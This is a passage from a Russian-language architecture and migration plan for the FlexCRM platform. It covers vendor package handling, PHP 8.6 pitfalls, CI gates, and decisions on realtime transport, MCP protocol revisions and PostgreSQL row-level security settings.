   - Снять `git diff` в `.private-vendor/{billium,commerz,controllm}`, вынести нейтральные правки и фиксы PHP 8.6 в ветки/теги соответствующих репозиториев (PR-05), запушить в remote, прописать 40-символьные `commit_sha` и матрицу `allowed_consumers` в `private-packages.json`, выполнить `tools/bin/fetch-private --clean` до получения `"worktree_clean": true` у всех 18 пакетов.
3. **Кодогенерация `repositories` (`tools/bin/sync-vendor-repos`):**
   - Никакого `wikimedia/composer-merge-plugin` и никаких глобальных wildcard `../../.private-vendor/*/*`. Утилита `tools/bin/sync-vendor-repos` генерирует секцию `"repositories"` в каждом `apps/*/composer.json` и `packages/*/composer.json` (`"symlink": false, "reference": "auto"`) строго по `allowed_consumers`: `apps/feed/composer.json` физически лишается источника `chatom*` и `knowkit*`, а `apps/files` — `agentools/sdk`.

#### Критические подводные камни PHP 8.6.0 + Laravel 13.44 + PG 19
- **Рассинхрон криптографических хэшей RFC 8785 JCS (`at1:`) из-за `trim()` в PHP 8.6:** в PHP 8.6 функции `trim()`/`ltrim()`/`rtrim()` по умолчанию вырезают form feed `\f` (`0x0C`), а NUL-байт `\0` в системных/файловых вызовах кидает `ValueError`. **Правило:** запретить вызов неаргументированного `trim()` над пользовательскими и документными пэйлоадами до канонизации JCS и подписи Ed25519 (использовать явную маску `trim($v, " \n\r\t\v")`), а `\0` очищать на входе парсера чанков `KnowKit`.
- **Транзитивные коллизии в `apps/ai` и тильда-блокировки `~8.5.0`:** выровнять субпакеты `knowkit/*`, `agentools/*` и `vaulter-ai` на `laravel/ai: ^1.4.2`, `laravel/mcp: ^1.3.0` и `symfony/*: ^7.4 \| ^8.0`; обновить `openspout/openspout >= 4.33.0`; все CLI-анализаторы (`deptrac`, `roave/backward-compatibility-check`, `shipmonk/composer-dependency-analyser`) изолировать через `bamarni/composer-bin-plugin` или отдельные CI-образы, чтобы их ограничения `~8.5.0` не блокировали основной `composer install` на PHP 8.6.0.
- **Строгие сессии и депрекации PHP 8.6:** прогнать Rector по всем 18 пакетам (`spl_object_hash` → `spl_object_id`, вынос `return` из `finally`, замена `mb_ereg*`/`mb_split` на PCRE `u`) и проверить эквайринг/SSO редиректы `Billium`/`Commerz` при новых INI-дефолтах `session.use_strict_mode = 1` и `session.cookie_samesite = Lax`.

#### Сводный контур блокирующих CI-гейтов
- **7 экосистемных гейтов (#18):** `Gate 1` (валидация схемы `private-packages.json`, `worktree_clean === true`, совпадение `HEAD === commit_sha`, пустой `git status --porcelain`), `Gate 2` (`sync-vendor-repos --check`), `Gate 3` (`composer why-not php 8.6.0` + `composer-dependency-analyser` 0 shadow/unused), `Gate 4` (S17 нейтральность `packages/*` + `core:packman:compile --strict` `< 5ms` + S21 `auto_load_migrations === false`), `Gate 5` (Deptrac 3.0+ `--fail-on-uncovered` 0 утечек `VendorDomainPackages`), `Gate 6` (PHPStan max + `E_DEPRECATED` as error на PHP 8.6), `Gate 7` (18 сьютов `tests/Contract/VendorSpi/*` на PG 19 + PgBouncer `transaction mode` + `roave/backward-compatibility-check` в пакетах).
- **14 адверсариальных AI-гейтов (#4, `CI-AI-01` .. `CI-AI-14`):** IPI Exfiltration Harness (блок автономного egress/export + вырезание внешних картинок), 152-ФЗ Zero-PII Leak при нарезке стрима шагами по 1/2/3/7 байт (0 байт ПДн в сокете `AgentHub`, ИНН-10 `7707083893` открыт), 2-секундный отзыв ACL папки Vaulter с `EVIDENCE_NOT_FOUND`, mid-session отзыв `AppSeat` с мгновенным блоком `Approve` без сброса префикс-кэша, ControLLM Replay (`replayed === true` → 0 вызовов LLM) и `kill -9` после `persistWithFsync()`, OCC `409 ERR_OCC_VERSION_DRIFT` в HITL, запрет wildcard `ai.*` и cross-user эскалации без своего `AppSeat`, фаззинг Boundary-Free / JSON float, 64-поточный PgBouncer RLS + `FORCE RLS`, прогон миграций на `template_flexcrm_v1` и блок на `flexcrm_control`, запрет сетевого I/O внутри `DB::transaction()`, квота OCR 150 стр / max 2 jobs + проверка плана `halfvec_cosine_ops`, `v_ai_run_delegations` TTL `<= 900s` + Yjs `strict_profile`, и полный 152-ФЗ `ai.knowkit.purge_subject` с записью по Приказу РКН № 179.

---

## ЧАСТЬ 3. CONFLICTS & CRITICAL DECISIONS

Ниже зафиксированы архитектурные противоречия между Отчётом #4, Отчётом #18 и общесистемными инвариантами FlexCRM, а также обязательные канонические решения для реализации.

### Conflict 1: Realtime-транспорт — `Laravel Reverb` (#18) vs `Centrifugo v6 + Redis Streams` (#4 и остальная система)
- **Суть расхождения:**
  - В Отчёте #18 (§3 стр. 395, 439 и §4 стр. 503, 516 PR-03) замена неработающего за PgBouncer `PostgreSQL LISTEN/NOTIFY` в `vaulter-ai` формулируется как переход на интерфейс `ChatEventWakeup` поверх **Redis Streams / Laravel Reverb** (трактуя Reverb как штатный WebSocket-сервер).
  - В Отчёте #4 (§5 стр. 1334–1341) **Laravel Reverb прямо отвергнут (Вариант A)**: он нагружает PHP-рантайм, требует sticky-маршрутизации на балансировщике и **не имеет встроенного буфера истории и автоматического досыла пропущенных токенов** при кратковременном разрыве сети, что ломает посимвольный стриминг через `StreamingPiiDemasker`. Каноническим стандартом выбран **Centrifugo v6 + Redis Streams** (`history_size: 256`, `history_ttl: "300s"`, `force_recovery: true` по `epoch + offset`).
- **Каноническое решение (CRITICAL DECISION 1):**
  1. **В Upstream-PR (`PR-03` для `vaulter-ai`):** интерфейс `ChatEventWakeup` проектируется **100% транспортно-нейтральным** (допуская лёгкий драйвер Reverb для малых standalone-инсталляций FlexCMS, где нет Centrifugo).
  2. **В хост-платформе FlexCRM (все 6 клеток, включая `AgentRuntime` и `OfficeAiBridge` в `apps/ai`):** использование Laravel Reverb **запрещено**. Единственной шиной доставки realtime-событий и LLM-стримов фиксируется связка **Запись в БД (источник истины) / `StreamingPiiDemasker` → Redis 7 Streams → Centrifugo v6** (WebSocket + SSE recovery fallback, `0` блокировок PHP-FPM, `0` вызовов `PG LISTEN/NOTIFY`).

### Conflict 2: Ревизии протокола MCP (`2025-11-25` vs `2026-03-26` vs `2026-07-28`), мета-тулы и источник каталога операций
- **Суть расхождения:**
  - *Версии MCP и HITL-ответ:* публичные клиенты работают либо по ревизии `2025-03-26` / `2025-11-25` (Streamable HTTP с `initialize` и опциональным `Mcp-Session-Id`), либо по stateless-ревизии `2026-07-28` (SEP-2567/2575/2322: без `initialize` и `Mcp-Session-Id`, с `server/discover`, `_meta`, `resultType`, `ttlMs`/`cacheScope`), тогда как `knowkit/mcp-bridge` и `McpToolGovernance` используют внутренний идентификатор профиля **`2026-03-26`**, маршрутизирующие заголовки `Mcp-Method`/`Mcp-Name` и тип `InputRequiredResult` (#18) наряду с `McpExecutionOutcome::confirmationRequired` + HTTP `/v1/confirmations/{id}/approve` (#4).
  - *Имена инструментов поиска:* Отчёт #4 задаёт 8 Pinned Meta-Tools (`flex.discover_tools`, `flex.describe_tool`, `flex.invoke_tool`, `flex.list_domains`, `flex.confirmation_status`, `knowkit.search`, `knowkit.disclose_evidence`, `office.protocol`), а Отчёт #18 (§3 стр. 437) предлагает имена `flexcrm.tools.search` и `flexcrm.tools.execute`.
  - *Источник каталога:* Отчёт #4 загружает тулы из подписанных файлов `contracts/<cell>/mcp-tools.json`, тогда как Отчёт #18 вводит компилируемый слот `flexcrm.operations` (`OperationContributor`).
- **Каноническое решение (CRITICAL DECISION 2):**
  1. **Dual-Handshake Stateless Transport:** `McpStreamableHttpController` обязан принимать и `initialize` (для клиентов `2025-11-25` / `2026-03-26`), и `server/discover` + `_meta` (для клиентов `2026-07-28`), никогда не создавая серверного state по `Mcp-Session-Id` в PHP-FPM; при срабатывании HITL внешний MCP-ответ сериализует `confirmationGate` в `InputRequiredResult`, подтверждаемый исключительно через единый `StrictHitlGateAuthorizer`.
  2. **Единые имена 8 Pinned Meta-Tools:** зафиксировать нейминг из Отчёта #4 (`flex.discover_tools`, `flex.describe_tool`, `flex.invoke_tool` и др., где префикс `flex.` конфигурируется хостом по S17); дублирующие `flexcrm.tools.search`/`execute` не создавать.
  3. **Единый пайплайн `flexcrm.operations` → `mcp-tools.json`:** классы `OperationContributor` (слот `flexcrm.operations`) в каждой клетке являются первичным источником истины в коде; AOT-компилятор `core:packman:compile` валидирует схемы на Boundary-Free & No-Float и детерминированно генерирует + подписывает Ed25519 артефакт `contracts/<cell>/mcp-tools.json` (проверяемый на N−1 совместимость в Gate S13), который читает `DynamicToolsetCatalog` в `apps/ai`.

### Conflict 3: Границы Upstream-PR vs Host Adapters, петля вызова `AgentRuntime → McpHub` и GUC `app.tenant_id` vs `app.company_id`
- **Суть расхождения:**
  - *GUC в PostgreSQL 19 RLS:* PR-06 для пакета `tenant` v2 (#18) устанавливает `SELECT set_config('app.tenant_id', $1, true)`, тогда как все RLS-политики таблиц `ai.*` внутри физической БД аккаунта `acc_<hex>` (#4) фильтруют L2-компании по `current_setting('app.company_id', true)`.
  - *Таблица vs VIEW `v_ai_run_delegations`:* Отчёт #4 создаёт базовую таблицу `ai.v_ai_run_delegations` с `FORCE RLS`, а Отчёт #18 указывает на SQL-представление в пакете `vaulter-ai`, обходящее RLS владельцем представления без `WITH (security_invoker = true)`.
  - *Путь вызова тулов и биллинга в `apps/ai`:* диаграмма в Отчёте #18 (§3 стр. 466–478) показывает упрощённый `reserveBudget → settleBudget` и сетевой вызов `AgentRuntime → Streamable HTTP POST /mcp → McpHub`, тогда как Отчёт #4 требует 7-шаговый локальный PG CAS + `fsync` квитанции (`ControLlmWireMeteringAdapter` + `ReceiptStore`) и прямой вызов `WireOperationMcpExecutor`.
- **Каноническое решение (CRITICAL DECISION 3):**
  1. **Жёсткий водораздел Upstream vs Host:** в `.private-vendor/*` разрешены **только** 7 продуктово-нейтральных инфраструктурных PR (`PR-01..PR-07`). Вся бизнес-специфика FlexCRM — 5D-пересечение прав, `AppSeat` предикаты AzGuard, 152-ФЗ `ai.ai_pii_map` + журнал Приказа РКН № 179, монотонная Taint Lattice, `SmetaValidator` 421/пр и связка `SaasBilling`/`AiMetering` — реализуется **строго в хост-модулях `modules/*` и адаптерах `Infrastructure/`**.
  2. **Двойной транзакционный GUC (S08) + `security_invoker`:** внутри тенантной БД `acc_<hex>` транзакционный middleware `packages/runtime` обязан первым запросом выставлять **оба** параметра: `SELECT set_config('app.tenant_id', $accountId, true), set_config('app.company_id', $companyId, true)`; все политики RLS оборачивают чтение GUC в `(SELECT ...)` для InitPlan PG 19, а любые SQL VIEW в `vaulter-ai` и других пакетах создаются строго с `WITH (security_invoker = true)`.
  3. **In-Process Tool Dispatch & 7-Step CAS Metering:** внутри `apps/ai` воркер `AgentRuntime` вызывает `WireOperationMcpExecutor` напрямую в памяти процесса (без лишней петли HTTP `POST /mcp` на себя же), а учёт токенов обязан идти по полному 7-шаговому протоколу Отчёта #4 (`reserve_v2` → `authorize_dispatch(replayed === false)` → локальный PG CAS `COMMIT` → стрим `AgentHub` вне транзакции → `ReceiptStore::persistWithFsync()` → `capture_v2`/`record_overdraft_v2` в 15-state ledger `modules/central/AiMetering`).
